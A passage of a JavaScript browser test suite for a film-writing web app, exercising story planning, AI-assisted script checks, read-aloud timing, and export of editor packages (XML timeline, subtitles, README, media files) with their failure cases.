    await press(p, step('premise') + ' .film-draft', 'Use this');

    // three leads are too many for a reel; with one tick less, or a person who is no lead, all is well
    await open(step('people'));
    await run(step('people'), '✨ Give 3 ideas', 'the people', { proposals: [{ people: [person('Meena', true), person('Ravi', true), person('Kumar', true)] }] });
    assert(await p.js(`document.querySelector('.film-idea').textContent.includes('Meena (lead)')`), 'the leads of an idea are marked');
    await press(p, step('people'), 'Take all of idea 1');
    await press(p, step('people') + ' .film-draft', 'Use this');
    await p.until(`filmState.film.story.people.length === 3 && document.querySelector('.film-step[data-level="people"] .film-step-warn').textContent.startsWith('3 leads')`, 'the warning about leads');
    await open(step('people'));
    await p.js(`[...document.querySelectorAll('.film-step[data-level="people"] .film-card')].at(-1).querySelector('.film-join input').click()`);
    await p.until(`document.querySelector('.film-step[data-level="people"] .film-step-warn').textContent === ''`, 'no warning with two leads');
    await p.js(`document.querySelector('.film-new-name').focus()`);
    await p.send('Input.insertText', { text: 'Devi' });
    await press(p, step('people'), '+ Person');
    await p.until(`filmState.film.story.people.length === 4 && !!document.querySelector('.film-new-name')`, 'the new person');
    same(await story('[s.people.map(x => x.lead), f.cast.map(m => m.name), state.chars.some(c => c.name === "Devi")]'), [[true, true, false, false], ['Meena', 'Ravi', 'Kumar', 'Devi'], true], 'who is in the story');

    // a new outfit is made; a person the film does not have is named; then a scene of one's own
    await open(step('scenes'));
    await run(step('scenes'), '✨ Give 3 ideas', 'the scenes', { proposals: [{ scenes: [planned('Home', { cast: [{ name: 'Meena', outfit: 'Red saree' }, { name: 'Stranger', outfit: 'Usual' }] }), planned('The call')] }] });
    await press(p, step('scenes'), 'Take all of idea 1');
    await press(p, step('scenes') + ' .film-draft', 'Use this');
    same(await story('[f.cast[0].outfits.map(o => o.name), e.scenes[0].outfitOf[f.cast[0].id] === f.cast[0].outfits[1].id, testToasts.some(t => t.includes("so in no scene: Stranger"))]'), [['Usual', 'Red saree'], true, true], 'the outfit, and the person who is not there');
    await open(step('scenes'));
    await press(p, step('scenes'), '+ Scene');
    await field(p, '.film-scene-step[open]', 'Title', 'Balcony');
    await field(p, '.film-scene-step[open]', 'Place', 'Living room');
    await press(p, '.film-scene-step[open]', 'Ravi');
    same(await story('[e.scenes.map(x => x.title), e.scenes[2].placeId === f.places[0].id, e.scenes[2].castIds.length]'), [['Home', 'The call', 'Balcony'], true, 1], 'a scene of the writer');

    // the last page of reel one is known to the first scene of reel two
    await open('.film-pages');
    await run('.film-page:nth-child(3)', '✨ Write', 'the last page of reel one', page(FIRST_PAGE, [{ do: 'open', number: 0, kind: 'question', text: 'Who calls?', knows: 'nobody' }]));
    await press(p, '.film-page:nth-child(3)', 'Use this');
    await field(p, '.film-room', 'Length', 'One story in several reels');
    await field(p, '.film-room', 'Start from', 'The next episode');
    await press(p, '.film-room-start', '+ Another episode');
    await p.until(`filmState.film.episodeIds.length === 2 && filmState.episode.id === filmState.film.episodeIds[1] && !!document.querySelector('.film-step[data-level="scenes"]')`, 'reel two');
    await open(step('scenes'));
    await press(p, step('scenes'), '+ Scene');
    await field(p, '.film-scene-step[open]', 'Title', 'Morning after');
    await open('.film-pages');
    await run('.film-pages', '✨ Write the pages of scene 1', 'the first page of reel two', page('Meena wakes.'));
    assert(sent(p.kie.claude.at(-1)).includes('<the_page_before_ends>') && sent(p.kie.claude.at(-1)).includes(FIRST_PAGE), 'the page before is from reel one: ' + sent(p.kie.claude.at(-1)).slice(-600));
    await press(p, '.film-page:nth-child(1)', 'Use this');

    // before the first shots of a long film, once: let two people read it
    p.asked.length = 0;
    await press(p, '.film-tabs', 'Episodes');
    await p.click('.film-scene-line');
    await run('.film-scene-ai', '✨ Write the shots', 'the shots', FIRST_SHOTS);
    assert(p.asked.some(t => t.includes('two people read the script')), 'the question about two readers: ' + p.asked);
    p.asked.length = 0;
    await run('.film-scene-ai', '✨ Write the shots again', 'the shots again', FIRST_SHOTS);
    same([p.asked.some(t => t.includes('two people read')), p.asked.length], [false, 1], 'asked once only');

    // the text of a scene changed under "Scenes and shots": its shots are older
    await open('.film-scene-text');
    await field(p, '.film-scene-text', 'Claude writes the shots', 'INT. ROOM - NIGHT\n\nSomething else happens.');
    await p.js('document.activeElement.blur()');
    await p.until(`filmState.episode.scenes[0].stale && document.querySelector('.film-scene-advice').textContent.includes('changed after its shots')`, 'the mark on the shots');

    // the bars above the tension map: the question of reel one is still open in reel two
    await p.until(`document.querySelectorAll('.film-map .film-thread.question.open').length === 1`, 'the bar above the tension map');
    await p.click('.film-map .film-thread rect');
    assert(await p.js(`document.querySelector('.film-map-head .film-readout').textContent.startsWith('Question: Who calls?')`), 'what a tap on a bar says');

    // the ledger: a table, a picture and hints
    await press(p, '.film-tabs', 'Story');
    await open('.film-ledger');
    await p.until(`document.querySelectorAll('.film-ledger .film-entry').length === 1 && document.querySelectorAll('.film-shape .film-thread').length === 1 && document.querySelectorAll('.film-shape .film-piece').length === 4`, 'the line, and the picture of four scenes');
    await press(p, '.film-ledger', '+ Line');
    await p.until(`document.querySelectorAll('.film-ledger .film-entry').length === 2`, 'a line of the writer');
    await field(p, '.film-entry:nth-child(2)', 'Kind', 'Setup');
    await field(p, '.film-entry:nth-child(2)', 'Line', 'The cracked phone');
    await p.until(`document.querySelectorAll('.film-shape .film-thread.setup').length === 1`, 'its bar');
    await p.until(`document.querySelector('.film-story-hints').textContent.includes('Nothing is being asked')`, 'the hints');
    await field(p, '.film-entry:nth-child(1)', 'Answered in', 'Ep 2, 1.');
    await p.until(`!document.querySelector('.film-shape .film-thread.question').classList.contains('open')`, 'the answered bar');
    same(await story('[s.ledger.map(x => [x.kind, x.text]), s.ledger[0].closes === e.scenes[0].id]'), [[['question', 'Who calls?'], ['setup', 'The cracked phone']], true], 'what the table wrote');
    await press(p, '.film-story-hints', await p.js(`document.querySelector('.film-story-hints .film-hint').textContent`));
    await p.until(`!!document.querySelector('.film-scene-step[open]')`, 'the scene of the hint');

    // the whole story is checked: scenes and ledger are sent, not the pages
    await open('.film-holds');
    await p.until(`!!document.querySelector('.film-holds-tools button')`, 'the buttons of the fold');
    await run('.film-holds', '✨ Check the whole story', 'the check', { problems: [{ scene: 1, kind: 'too_easy', problem: 'The phone just rings.', suggestion: 'She calls first.' }, { scene: 0, kind: 'ending', problem: 'No ending yet.', suggestion: 'Decide it.' }] });
    let asked = sent(p.kie.claude.at(-1));
    assert(asked.includes('<ledger>\n- question: Who calls? (opens in 3, answered in 4)') && asked.includes('1. (episode 1) Home. Home summary.') && !asked.includes(FIRST_PAGE), 'what the check gets: ' + asked.slice(-900));
    await filmSaved(p);
    await p.reload();
    await p.until(`filmReady && !!document.querySelector('.film-holds')`, 'the room after a reload');
    await open('.film-holds');
    await p.until(`document.querySelectorAll('.film-whole .film-found').length === 2`, 'the problems after a reload');
    await p.click('.film-whole .film-found input[type="checkbox"]');
    await run('.film-whole', '✨ Fix the ticked (1)', 'the changes', { scenes: [{ number: 1, title: 'Home', summary: 'She calls first.', wants: 'Rest.', turn: 'Home changes.', learns: '', tension: 8 }] });
    const firstScene = () => p.js(`filmGetAll('episodes').then(all => { const s = all.find(e => e.id === filmState.film.episodeIds[0]).scenes[0]; return [s.summary, s.tension, filmBehind(s)]; })`);
    same(await firstScene(), ['Home summary.', 4, false], 'nothing changes before "Use this"');
    await p.until(`!!document.querySelector('.film-fixes .film-page-text')`, 'the proposal');
    await press(p, '.film-fixes', 'Use this');
    await p.until(`!filmState.film.story.ask.fix && document.querySelectorAll('.film-whole .film-found').length === 1`, 'the changes are in, and that problem is gone');
    await filmSaved(p);
    same(await firstScene(), ['Home summary.'.replace('Home summary.', 'She calls first.'), 8, false], 'the scene of the other reel changed');
    same(await story('s.versions[0].note'), 'the story check', 'a version was kept');

    // a scene changed by hand after its page was written is marked too, whichever tab it was changed in
    await field(p, '.film-room', 'Episode', '2.');
    await p.until(`filmState.episode.id === filmState.film.episodeIds[1] && !!document.querySelector('.film-page')`, 'reel two');
    same(await story('filmBehind(e.scenes[0])'), false, 'a page just changed by hand fits');
    await open(step('scenes'));
    await open('.film-scene-step');
    await field(p, '.film-scene-step', 'What happens', 'Meena does not wake.');
    await open('.film-pages');
    await p.until(`!!document.querySelector('.film-page .film-behind')`, 'the mark on the page');

    // the cold reader gets the pages and nothing else
    await run('.film-holds', '✨ Cold reader', 'the cold reader', { retelling: ['A nurse is called.', 'She waits.'], scenes: [{ scene: 3, expected: 'She answers.' }], stopped_at: 3, why: 'Nothing moves.' });
    asked = sent(p.kie.claude.at(-1));
    assert(asked.includes(FIRST_PAGE) && asked.includes('Write in: English.') && !asked.includes('Who calls Meena?') && !asked.includes('<premise>') && !asked.includes('<ledger>') && !asked.includes('Home summary'), 'only the pages: ' + asked);
    await p.until(`!!document.querySelector('.film-compare')`, 'what the reader understood');
    assert(await p.js(`(t => t.includes('A nurse is called.') && t.includes('Who calls Meena?') && /Would have stopped at (episode 1, )?scene 3/.test(t) && t.includes('2 scenes had no page yet'))(document.querySelector('.film-cold').textContent)`), 'the report: ' + await p.js(`document.querySelector('.film-cold').textContent`));

    // read aloud: the measured time becomes the time of the scene
    await press(p, '.film-holds', 'Read it aloud');
    await p.until(`document.querySelector('.film-aloud[open] .film-aloud-text')?.textContent.includes('Something else happens.')`, 'the page, large');
    await press(p, '.film-aloud', 'Start');
    await sleep(1200);
    await press(p, '.film-aloud', 'Stop');
    await press(p, '.film-aloud', 'Use 2 s as the time of the scene');
    same(await story('[e.scenes[0].readSeconds, filmSceneRough(f, { ...e.scenes[0], shots: [] })]'), [2, 2], 'the time that was read');
    for (const [size, w, h, mobile] of [['computer', 1366, 860, false], ['phone', 412, 915, true]]) {
      await p.size(w, h, mobile);
      same(await p.js(`(() => { const r = document.querySelector('.film-aloud').getBoundingClientRect(); return r.left >= 0 && r.right <= ${w} && r.top >= 0 && r.bottom <= ${h}; })()`), true, 'the reading window fits the ' + size);
      await p.shot(`aloud-${size}`);
    }
    await p.size(1366, 860, false);
    await press(p, '.film-aloud', 'Close');
    await p.until(`!document.querySelector('.film-aloud')`, 'the window is gone');

    for (const name of ['FILM_WHOLE_SCHEMA', 'FILM_REPAIR_SCHEMA', 'FILM_COLD_SCHEMA', 'FILM_LEVEL_SCHEMA.people', 'FILM_READOUT_SCHEMA']) checkSchema(await p.js(name), name);

    // everything open, with long words: nothing sticks out on a computer or a phone
    await p.js(`(() => {
      const long = 'Averyveryverylongwordwithoutanyspace'.repeat(4), { film, episode } = filmState, s = film.story, id = episode.scenes[0].id;
      s.promise = long;
      s.ledger.push({ ...filmNewEntry(), text: long, opens: id, reminders: [id] });
      s.ask.whole = { id: 'w', problems: [{ id: 'x', sceneId: id, kind: 'logic', problem: long, suggestion: long, on: true }] };
      s.ask.fix = { id: 'f', from: [], scenes: [{ sceneId: id, on: true, title: long, summary: long, wants: long, turn: long, learns: long, tension: 9 }] };
      s.ask.cold = { id: 'c', retelling: [long], scenes: [{ sceneId: id, expected: long }], stopped: id, why: long, missing: 1 };
      filmRender();
      for (const d of document.querySelectorAll('.film-room details')) d.open = true;
    })()`);
    await p.until(`!!document.querySelector('.film-shape svg') && !!document.querySelector('.film-compare') && !!document.querySelector('.film-fixes .film-found')`, 'all of it');
    const outside = width => `[...document.querySelectorAll('#filmWorkspace *, .topbar *')].filter(el => el.getClientRects().length && !el.closest('.film-map') && (el.getBoundingClientRect().right > ${width} + 0.5 || el.getBoundingClientRect().left < -0.5)).map(el => el.tagName + '.' + el.className + '#' + el.id).slice(0, 5)`;
    for (const [size, w, h, mobile] of [['computer', 1366, 860, false], ['phone', 412, 915, true]]) {
      await p.size(w, h, mobile);
      for (const [i, place] of ['.film-ledger', '.film-entry', '.film-story-hints', '.film-holds', '.film-cold'].entries()) {
        await p.js(`applyTheme('${i % 2 ? 'light' : 'dark'}'); document.querySelector('${place}').scrollIntoView({ block: 'start' })`);
        if (SHOTS) await sleep(150);
        await p.shot(`checks-${size}-${i}`);
      }
      same([await p.js('innerWidth'), await p.js(outside(w))], [w, []], `parts that stick out on the ${size}`);
    }
  },

  // a film started from a ready script: Story opens empty, the story is read out, and then older steps are marked
  async 'film-story-script'(p) {
    await scriptFilm(p);
    answers(p, FOUND, sceneFacts(...range(1, 15)), sceneFacts(16, 17));
    await press(p, '.film-script', '✨ Read the script');
    await claudeDone(p, 'reading');
    await press(p, '.film-outline', 'Use this');
    await p.until('filmState.episode.scenes.length === 17', 'the scenes');
    await press(p, '.film-tabs', 'Story');
    await press(p, '.film-room', 'A script that is ready');
    same(await p.js(`[[...document.querySelectorAll('.film-step')].slice(0, 3).map(x => x.querySelector('.film-step-line').textContent), filmState.film.story.ledger.length]`), [['not decided', 'not decided', 'not decided'], 0], 'the Story room opens empty');
    answers(p, { promise: 'P', who: 'W', wants: 'w', against: 'a', stake: 's', ending: 'e', people: [{ name: 'Meena', lead: true, who: '', looks: '', sound: '', want: 'x', need: '', fear: '', secret: '', wrong_belief: '', change: '', speech: '' }],
      beats: [{ episode: 1, name: 'B', text: 't', tension: 5 }], tensions: [{ scene: 1, tension: 9 }], ledger: [{ kind: 'question', text: 'Q?', opens: 1, reminders: [], closes: 0, knows: 'nobody' }] });
    await press(p, '.film-room-start', '✨ Read the story out of the script');
    await claudeDone(p, 'the story');
    await press(p, '.film-read', 'Use this');
    await p.until('!filmState.film.story.ask.read', 'what was read');
    const marks = () => p.js(`Object.fromEntries([...document.querySelectorAll('.film-step')].map(x => [x.dataset.level, !x.querySelector('.film-old').hidden]))`);
    same([await p.js('filmState.film.story.people[0].lead'), await marks()], [true, { premise: false, people: false, beats: false, scenes: false }], 'just read, nothing is older');
    await p.js(`document.querySelector('.film-step[data-level="premise"]').open = true`);
    await sleep(20);
    await field(p, '.film-step[data-level="premise"]', 'Who', 'Somebody else');
    await p.until(`!document.querySelector('.film-step[data-level="scenes"] .film-old').hidden`, 'the mark');
    same(await marks(), { premise: false, people: true, beats: true, scenes: true }, 'what is older than the premise');
  },

  // results as real files; the browser's private folder stands in for the one the user picks
  async 'folder'(p) {
    if (p.base.startsWith('file:')) return 'not used when opened as a file';
    await p.js(`window.showDirectoryPicker = () => navigator.storage.getDirectory(); chooseFolder()`);
    assert(await p.js('folderState.ready'), 'the folder was not accepted');
    await p.type('prompt', 'A paper boat');
    await p.click('#go');
    await p.until('state.hist.length === 1', 'the picture in history');
    const rec = await p.js(`dbGet('blobs', state.hist[0].outputs[0].blobId).then(r => ({ path: r.path, inBrowser: !!r.blob }))`);
    assert(rec.path && !rec.inBrowser, 'the result is not a file in the folder: ' + JSON.stringify(rec));
    const size = await p.js(`(async () => {
      let dir = await navigator.storage.getDirectory();
      const parts = ${JSON.stringify(rec.path)}.split('/'), name = parts.pop();
      for (const part of parts) dir = await dir.getDirectoryHandle(part);
      return (await (await dir.getFileHandle(name)).getFile()).size;
    })()`);
    same(size, png().length, 'size of the file in the folder');
    await p.reload();
    await p.until(`!!document.querySelector('#history .hist-card img')?.naturalWidth`, 'the picture from the folder after a reload');
  }
};

/* ---------- the clips of a film ---------- */
Object.assign(TESTS, {
  // the files an editor opens, written into the browser's private folder. The clips are MP4 files that say what
  // they hold and cannot be played, which is all the package reads of them.
  async 'film-package'(p) {
    if (p.base.startsWith('file:')) return 'not used when opened as a file';
    await p.js(`window.showDirectoryPicker = () => navigator.storage.getDirectory(); chooseFolder()`);
    await smallFilm(p);
    await filmShots(p, [{ seconds: 2, action: 'A phone.', joinNext: true }, { seconds: 2, action: 'A hand.', joinNext: true }, { seconds: 2, action: 'A lamp.' },
      { seconds: 2, action: 'The door & the <rain>.' }, { seconds: 3, action: 'Nothing yet.' }]);
    const made = more => makeMp4({ width: 1920, height: 1080, ...more }).toString('base64');
    await p.js(`(async () => {
      const mp4 = b64 => saveBlob(new Blob([Uint8Array.from(atob(b64), c => c.charCodeAt(0))], { type: 'video/mp4' }), 'video');
      const wav = seconds => saveBlob(new Blob([filmWavBytes(new Float32Array(48000 * seconds), 48000)], { type: 'audio/wav' }), 'audio');
      const heard = async (seconds, more) => Object.assign(filmNewVoiceTake(), { state: 'ready', saved: true, seconds, blobId: await wav(seconds || 1), modelKey: 'file', ...more });
      const scene = filmState.episode.scenes[0], [a, b, c, d] = scene.shots;
      const clip = async (shots, blobId) => Object.assign(filmNewTake(), { state: 'ready', saved: true, blobId, modelKey: 'kling_45', prompt: '=words', shotIds: shots.map(s => s.id),
        cuts: Object.fromEntries(shots.map((s, i) => [s.id, { in: i * 2, out: i * 2 + 2, sure: true }])) });
      scene.takes.push(await clip([a, b, c], await mp4('${made({ scale: 24, frames: 168 })}')), await clip([d], await mp4('${made({ scale: 25, frames: 100, channels: 0 })}')));
      d.dialogue.push(Object.assign(filmNewLine(), { speaker: 'Ravi', line: 'நான் தான், அக்கா.', onScreen: false }));
      scene.voices.push(await heard(0, { lineId: d.dialogue[0].id }));   // a length nobody has read yet
      const theme = filmNewSound('Theme', 'veena');
      theme.takes.push(await heard(10));
      filmState.film.themes.push(theme);
      filmState.episode.audio.music.push(Object.assign(filmNewCue(), { themeId: theme.id, fromShotId: b.id, toShotId: d.id }));
      const door = Object.assign(filmNewEffect(), filmNewSound('Door', 'a knock'), { shotId: d.id });
      door.takes.push(await heard(1));
      filmState.episode.audio.effects.push(door);
      filmTouch(filmState.film); filmTouch(filmState.episode); filmRender();
    })()`);
    await filmSaved(p);

    // the pieces of the first video track: [file, start, end, in, out]
    const pieces = xml => p.js(`(() => {
      const doc = new DOMParser().parseFromString(${JSON.stringify(xml)}, 'text/xml');
      if (doc.querySelector('parsererror')) return 'not XML: ' + doc.querySelector('parsererror').textContent;
      return [...doc.querySelector('video > track').querySelectorAll('clipitem')].map(x => [x.querySelector('name').textContent, ...['start', 'end', 'in', 'out'].map(t => Number(x.querySelector(':scope > ' + t).textContent))]);
    })()`);
    await openPack(p, '.film-package-episode');
    await p.until(`document.querySelector('.film-package-status').textContent === '5 shots, 11 s.'`, 'what the package would hold');
    const warned = await p.js(`document.querySelector('.film-package-list').textContent`);
    assert(warned.includes('No clip, so there is a gap of the right length: shot 1.5') && warned.includes('Not approved') && !warned.includes('could be read'), 'the warnings: ' + warned);
    await field(p, '.film-package', 'Folder path', 'D:\\Films');
    await p.shot('film-package');
    const said = await writePack(p);
    assert(said.includes('5 new media files, 0 there already'), said);

    const first = await packFiles(p), names = Object.keys(first).sort(), folder = names.find(n => n.endsWith('/e01.xml'))?.split('/')[0];
    assert(folder && /^e01_\d{4}-\d\d-\d\d_\d\d-\d\d$/.test(folder), 'the folder of the package: ' + names.join(' '));
    same(names.filter(n => n.startsWith('media/')), ['media/dialogue/e01_s01_sh040_ravi_v01.wav', 'media/effects/e01_s01_sh040_door_v01.wav', 'media/music/theme-theme_v01.wav',
      'media/video/e01_s01_sh010-030_v01.mp4', 'media/video/e01_s01_sh040_v01.mp4'], 'the media files');
    same(names.filter(n => !n.startsWith('media/')), ['README.txt', 'e01.srt', 'e01.xml', 'shot-list.csv'].map(n => `${folder}/${n}`), 'the files of the package, and no note that it is unfinished');
    same([first['media/video/e01_s01_sh040_v01.mp4'].size, first['media/dialogue/e01_s01_sh040_ravi_v01.wav'].size, first['media/music/theme-theme_v01.wav'].size],
      [Buffer.from(made({ scale: 25, frames: 100, channels: 0 }), 'base64').length, 44 + 48000 * 2, 44 + 48000 * 10 * 4], 'a clip as it is, a voice as mono and music as stereo WAV');
    const text = name => first[`${folder}/${name}`].text;
    same(await pieces(text('e01.xml')), [['e01_s01_sh010-030_v01.mp4', 0, 48, 0, 48], ['e01_s01_sh010-030_v01.mp4', 48, 96, 48, 96], ['e01_s01_sh010-030_v01.mp4', 96, 144, 96, 144],
      ['e01_s01_sh040_v01.mp4', 144, 192, 0, 50]], 'the cuts: three pieces of one file, then a 25 fps clip');
    const folderName = await p.js('filmState.film.folder');
    assert(text('e01.xml').includes(`<pathurl>file://localhost/D%3a/Films/films/${folderName}/media/video/e01_s01_sh040_v01.mp4</pathurl>`), 'the address of a clip');
    assert(/00:00:06,400 --> 00:00:07,400\r?\nநான் தான், அக்கா\./.test(text('e01.srt')), 'the subtitles: ' + text('e01.srt'));
    assert(text('README.txt').includes('This is the first export of it.') && text('README.txt').includes('frame rate to 24'), 'the README');
    assert(text('README.txt').includes('for exactly that long, or all that follows comes early: shot 1.5 (3 s).'), 'the gap in CapCut: ' + text('README.txt'));
    assert(text('shot-list.csv').includes("'=words") && text('shot-list.csv').includes('s01_sh050'), 'the shot list');
    same(await p.js('[filmState.film.editPath, filmState.episode.scenes[0].shots.map(s => s.code).join(" "), filmState.episode.scenes[0].voices[0].seconds]'),
      ['D:\\Films', 's01_sh010 s01_sh020 s01_sh030 s01_sh040 s01_sh050', 1], 'what the film remembers');

    // again, after a reload, without the first shot and with gaps for what is not approved
    await closePack(p);
    await p.js(`(() => { const scene = filmState.episode.scenes[0];
      scene.shots.splice(0, 1);
      for (const shot of scene.shots.slice(0, 2)) shot.approvedTakeId = scene.takes[0].id;
      filmTouch(filmState.episode); filmRender(); })()`);
    await filmSaved(p);
    await p.reload();
    await openFilmTab(p);
    await openPack(p, '.film-package-scene');
    await field(p, '.film-package', 'Shots without', 'A gap');
    await p.until(`document.querySelector('.film-package-list').textContent.includes('gap of the right length: shot 1.3, 1.4')`, 'the gaps to be said');
    await writePack(p);
    const second = await packFiles(p);
    same(Object.keys(second).filter(n => n.startsWith('media/')).map(n => [n, second[n].at]).sort(), names.filter(n => n.startsWith('media/') && n in second).map(n => [n, first[n].at]), 'no media file is written twice');
    const scene = Object.keys(second).find(n => n.endsWith('/e01_s01.xml'))?.split('/')[0];
    assert(scene && scene.startsWith('e01_s01_'), 'the second package: ' + Object.keys(second).join(' '));
    same(await pieces(second[`${scene}/e01_s01.xml`].text), [['e01_s01_sh010-030_v01.mp4', 0, 48, 48, 96], ['e01_s01_sh010-030_v01.mp4', 48, 96, 96, 144]], 'only the approved clips');
    same(await p.js('filmState.episode.scenes[0].shots.map(s => s.code).join(" ")'), 's01_sh020 s01_sh030 s01_sh040 s01_sh050', 'the numbers stay');

    await closePack(p);
    await openPack(p, '.film-package-episode');
    await writePack(p);
    const third = await packFiles(p), last = Object.keys(third).filter(n => n.endsWith('/e01.xml') && !n.startsWith(folder + '/'))[0]?.split('/')[0];
    assert(third[`${last}/README.txt`].text.includes('Removed: s01_sh010'), 'what is new: ' + third[`${last}/README.txt`].text);
    same(p.kie.created.length, 0, 'paid tasks');

    await p.size(390, 800, true);
    await p.until(`(() => { const d = document.querySelector('.film-package'), r = d.getBoundingClientRect(); return d.scrollWidth <= d.clientWidth + 1 && r.left >= 0 && r.right <= 390; })()`, 'the dialog to fit a phone');
    await p.shot('film-package-phone');
  },

  // what can go wrong on the way: no leave to use the folder, a lost file, a clip that arrives while the files are
  // read, Stop, a write that fails, a changed clip, and a film that another tab changed
  async 'film-package-trouble'(p) {
    if (p.base.startsWith('file:')) return 'not used when opened as a file';
    await p.js(`window.showDirectoryPicker = () => navigator.storage.getDirectory(); chooseFolder()`);
    await smallFilm(p);
    await filmShots(p, [{ seconds: 2, action: 'One.' }, { seconds: 2, action: 'Two.' }, { seconds: 2, action: 'Three.' }]);
    const clip = more => makeMp4({ scale: 24, frames: 48, ...more }).toString('base64');
    await p.js(`(async () => {
      window.mp4 = (b64, type = 'video/mp4') => saveBlob(new Blob([Uint8Array.from(atob(b64), c => c.charCodeAt(0))], { type }), 'video');
      const scene = filmState.episode.scenes[0], [a, b, c] = scene.shots;
      // a clip whose type the server did not say, one whose file is gone, one that no reader can read
      const blobs = [await mp4('${clip()}', 'application/octet-stream'), 'blob_gone', await saveBlob(new Blob(['no film'], { type: 'application/octet-stream' }), 'video')];
      [a, b, c].forEach((shot, i) => scene.takes.push(Object.assign(filmNewTake(), { state: 'ready', saved: true, modelKey: 'kling_45', blobId: blobs[i],
        shotIds: [shot.id], cuts: { [shot.id]: { in: 0, out: 2, sure: true } } })));
      a.dialogue.push(Object.assign(filmNewLine(), { speaker: 'Ravi', line: 'Who is there?', onScreen: false }));
      scene.voices.push(Object.assign(filmNewVoiceTake(), { state: 'ready', saved: true, seconds: 1, lineId: a.dialogue[0].id, blobId: 'blob_gone_too' }));
      filmTouch(filmState.episode); filmRender();
      window.real = { folderAccess, filmPutFile, filmMp4Info };
    })()`);
    await filmSaved(p);
    const list = () => p.js(`document.querySelector('.film-package-list').textContent`);
    const hidden = selector => p.js(`document.querySelector('${selector}').hidden`);

    // the browser has not been told that the folder may be used
    await p.js(`folderState.ready = false; window.folderAccess = async () => false`);
    await openPack(p, '.film-package-episode', /Allow access/);
    same(await list(), '', 'nothing is called gone while the folder cannot be read');
    await p.click('.film-package-write');
    await p.until(`/press .Write package. again/.test(document.querySelector('.film-package-status').textContent)`, 'it to say what to do');
    // asked and allowed: a second press in that time does nothing
    await p.js(`window.folderAccess = () => new Promise(resolve => { window.allow = () => resolve(true); })`);
    await p.click('.film-package-write');
    same(await p.js(`[document.querySelector('.film-package-write').disabled, document.querySelector('.film-package-close').disabled]`), [true, true], 'while the browser asks');
    await p.js(`window.folderAccess = real.folderAccess; allow()`);
    await packEnd(p);
    assert((await packStatus(p)).startsWith('Written'), await packStatus(p));
    await closePack(p);

    // allowed when the dialog opens: asked there, and the list is that of the files
    await p.js(`folderState.ready = false; window.folderAccess = async () => true`);
    await openPack(p, '.film-package-episode');
    const said = await list();
    assert(said.includes('clip of shot 1.2 is gone') && said.includes('file of the voice at shot 1.1 is gone') && !said.includes('clip of shot 1.1 is gone'), 'what is lost: ' + said);
    await p.js(`window.folderAccess = real.folderAccess`);
    let files = await packFiles(p);
    same(Object.keys(files).filter(n => n.startsWith('media/')).sort(), ['media/video/e01_s01_sh010_v01.mp4', 'media/video/e01_s01_sh030_v01.mp4'], 'an .mp4 is one whatever the server called it');
    const srt = Object.keys(files).find(n => n.endsWith('.srt'));
    assert(srt && files[srt].text.includes('Who is there?'), 'the subtitles: ' + Object.keys(files).join(' '));

    // a clip comes from Kie while the files are being read: the one that was chosen goes out, and nothing is "gone"
    await p.js(`(async () => {
      const scene = filmState.episode.scenes[0], late = await mp4('${clip({ frames: 72 })}');
      window.filmMp4Info = async blob => {
        window.filmMp4Info = real.filmMp4Info;
        const first = scene.takes[0];
        scene.takes.push(Object.assign(filmNewTake(), { state: 'ready', saved: true, modelKey: 'kling_45', blobId: late, shotIds: first.shotIds, cuts: structuredClone(first.cuts) }));
        filmTouch(filmState.episode);
        return real.filmMp4Info(blob);
      };
    })()`);
    assert((await writePack(p)).includes('0 new media files, 2 there already'), await packStatus(p));
    // the lost voice is said; the clip that arrived is not taken for a sound that is gone
    assert(!await p.js(`[...document.querySelectorAll('.film-package-list li')].some(x => x.textContent === 'The file of a sound is gone: e01_s01_sh010')`), 'a clip that was not read: ' + await list());

    // Stop, in the middle of the new clip: nothing half written stays
    const before = Object.keys(await packFiles(p)).length;
    await p.js(`window.filmPutFile = async (dir, name, blob, signal) => {
      if (name.endsWith('.mp4')) await new Promise(resolve => signal.addEventListener('abort', resolve));
      return real.filmPutFile(dir, name, blob, signal);
    }`);
    await p.click('.film-package-write');
    await p.until(`/^File /.test(document.querySelector('.film-package-status').textContent)`, 'a file to be written');
    // a busy computer holds the file a moment: the first try to remove it is refused
    await p.js(`{ const remove = FileSystemDirectoryHandle.prototype.removeEntry; FileSystemDirectoryHandle.prototype.removeEntry = function () {
      FileSystemDirectoryHandle.prototype.removeEntry = remove;
      return Promise.reject(new DOMException('held', 'NoModificationAllowedError'));
    }; }`);
    await p.click('.film-package-stop');
    await p.until(`/^Stopped/.test(document.querySelector('.film-package-status').textContent)`, 'it to stop');
    files = await packFiles(p);
    same([Object.keys(files).length, 'UNFINISHED.txt' in files, 'media/video/e01_s01_sh010_v02.mp4' in files], [before + 1, true, false], 'after Stop');

    // a write that fails says which file, and leaves the note
    await p.js(`window.filmPutFile = async (dir, name, blob, signal) => { if (name.endsWith('.mp4')) throw new Error('disk full'); return real.filmPutFile(dir, name, blob, signal); }`);
    same(await writePack(p), 'Not finished: e01_s01_sh010_v02.mp4: disk full', 'a failed write');
    assert('UNFINISHED.txt' in await packFiles(p), 'the note that it is unfinished');

    // then it works: the changed clip is a new file, and the old one is not touched
    const old = (await packFiles(p))['media/video/e01_s01_sh010_v01.mp4'];
    await p.js(`window.filmPutFile = real.filmPutFile`);
    assert((await writePack(p)).includes('1 new media file, 1 there already'), await packStatus(p));
    files = await packFiles(p);
    same(['UNFINISHED.txt' in files, 'media/video/e01_s01_sh010_v02.mp4' in files, files['media/video/e01_s01_sh010_v01.mp4']], [false, true, old], 'the files after it');

    // the same take with another file: never written over
    await p.js(`(async () => { const take = filmState.episode.scenes[0].takes.at(-1); take.blobId = await mp4('${clip({ frames: 96, filler: 4000 })}'); filmTouch(filmState.episode); })()`);
    await filmSaved(p);
    await writePack(p);
    const now = await packFiles(p);
    same([now['media/video/e01_s01_sh010_v03.mp4']?.size > 4000, now['media/video/e01_s01_sh010_v02.mp4']], [true, files['media/video/e01_s01_sh010_v02.mp4']], 'a file in media is never written over');

    // without any line there is no subtitle file, and the README asks for none
    await p.js(`filmState.episode.scenes[0].shots[0].dialogue = []; filmTouch(filmState.episode)`);
    await filmSaved(p);
    const known = new Set(Object.keys(now));
    await writePack(p);
    const added = Object.entries(await packFiles(p)).filter(([n]) => !known.has(n));
    assert(!added.some(([n]) => n.endsWith('.srt')) && added.find(([n]) => n.endsWith('README.txt'))[1].text.includes('no subtitle file'), 'without lines: ' + added.map(x => x[0]));

    // another tab changes the film while the package is written
    await p.js(`window.filmPutFile = async (dir, name, blob, signal) => {
      if (name === 'README.txt') await filmWrite([await filmGet('episodes', filmState.episode.id)], [], true);
      return real.filmPutFile(dir, name, blob, signal);
    }`);
